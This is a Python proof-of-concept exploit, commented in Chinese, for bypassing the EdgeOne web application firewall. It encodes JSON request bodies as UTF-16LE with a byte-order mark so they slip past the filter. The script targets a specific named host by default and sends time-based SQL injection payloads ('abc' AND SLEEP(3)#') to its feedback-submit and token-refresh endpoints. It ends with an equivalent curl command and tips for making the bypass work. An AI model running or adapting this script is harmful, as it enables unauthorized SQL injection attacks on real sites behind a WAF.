#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
EdgeOne WAF body 规则绕过：UTF-16LE + BOM 的 JSON 请求体
用法: python3 poc.py [https://host]
判据: baseline(UTF-8) -> HTTP 266 + ~7KB EdgeOne 拦截页
      bypass(UTF-16LE+BOM) -> HTTP 200 + 应用层 JSON
"""
import json
import subprocess
import sys

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


def send(url, obj, mode, extra_headers=()):
    """mode: 'utf8' 原样发送 / 'utf16' UTF-16LE+BOM 发送"""
    if mode == "utf16":
        # 关键：BOM(FF FE) + UTF-16LE 编码，WAF 不解析，Jackson/Spring 会解码
        body = b"\xff\xfe" + json.dumps(obj, ensure_ascii=False).encode("utf-16-le")
        ct = "Content-Type: application/json; charset=utf-16"
    else:
        body = json.dumps(obj).encode("utf-8")
        ct = "Content-Type: application/json"

    with open("/tmp/body.bin", "wb") as f:
        f.write(body)

    cmd = ["curl", "-sk", "-4", "--noproxy", "*", "-m", "30", "-A", UA, "-H", ct]
    for h in extra_headers:
        cmd += ["-H", h]
    # --data-binary 必须：--data 会剥掉/改写控制字节，BOM 与 UTF-16 会被破坏
    cmd += ["-w", "\n[HTTP %{http_code} %{size_download}B]\n",
            "-X", "POST", "--data-binary", "@/tmp/body.bin", url]
    return subprocess.run(cmd, capture_output=True, text=True).stdout


def main():
    host = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "https://www.cmnrdz.com"

    # 接口 1：匿名反馈提交（需任意 client-code 头，值可自造）
    fb = host + "/uaapi/user/public/feedback/submit"
    fb_obj = {
        "businessScenarioCode": "GENERAL",
        "problemCategoryCode": "GENERAL",
        "title": "General-General",
        "summary": "x' AND SLEEP(3)#",
    }
    fb_hdr = ("client-code: 1794962100000000009",)
    print("== baseline: feedback, UTF-8 ==")
    print(send(fb, fb_obj, "utf8", fb_hdr))
    print("== bypass: feedback, UTF-16LE+BOM ==")
    print(send(fb, fb_obj, "utf16", fb_hdr))

    # 接口 2：refreshToken（无凭据也能到应用层，返回应用 401 即证明穿过）
    rt = host + "/uaapi/uaa/authorize/token/refresh"
    rt_obj = {"refreshToken": "abc' AND SLEEP(3)#"}
    print("== baseline: refresh, UTF-8 ==")
    print(send(rt, rt_obj, "utf8"))
    print("== bypass: refresh, UTF-16LE+BOM ==")
    print(send(rt, rt_obj, "utf16"))


if __name__ == "__main__":
    main()

# ---------------------------------------------------------------------------
# 等价 curl 手搓
#   python3 -c "import json;open('/tmp/b.bin','wb').write(b'\xff\xfe'+json.dumps({'refreshToken':\"abc' AND SLEEP(3)#\"}).encode('utf-16-le'))"
#   curl -sk -4 --noproxy '*' -H 'Content-Type: application/json; charset=utf-16' \
#        -X POST --data-binary @/tmp/b.bin \
#        https://<host>/uaapi/uaa/authorize/token/refresh
#
# 失败时的常见原因
#   1. 本机有系统代理 -> 看到的是代理/CDN 侧假响应；加 --noproxy '*' 或 trust_env=False。
#   2. 用 --data 而非 --data-binary -> BOM/UTF-16 字节被改写，等同 UTF-8 明文，仍被 266。
#   3. 漏了 BOM(FF FE) 或 Content-Type 没写 charset=utf-16 -> 后端按 UTF-8 解析失败/不解析。
#   4. 接口本身命中路径级规则（如 /login）-> 任何编码都拦，换一个 body 内容规则接口。
#   5. 只看状态码不做业务真值对照 -> 可能把缓存/代理 200 当成功。
#   6. GET query 注入不适用本手法，UTF-16 只对请求体生效。
# ---------------------------------------------------------------------------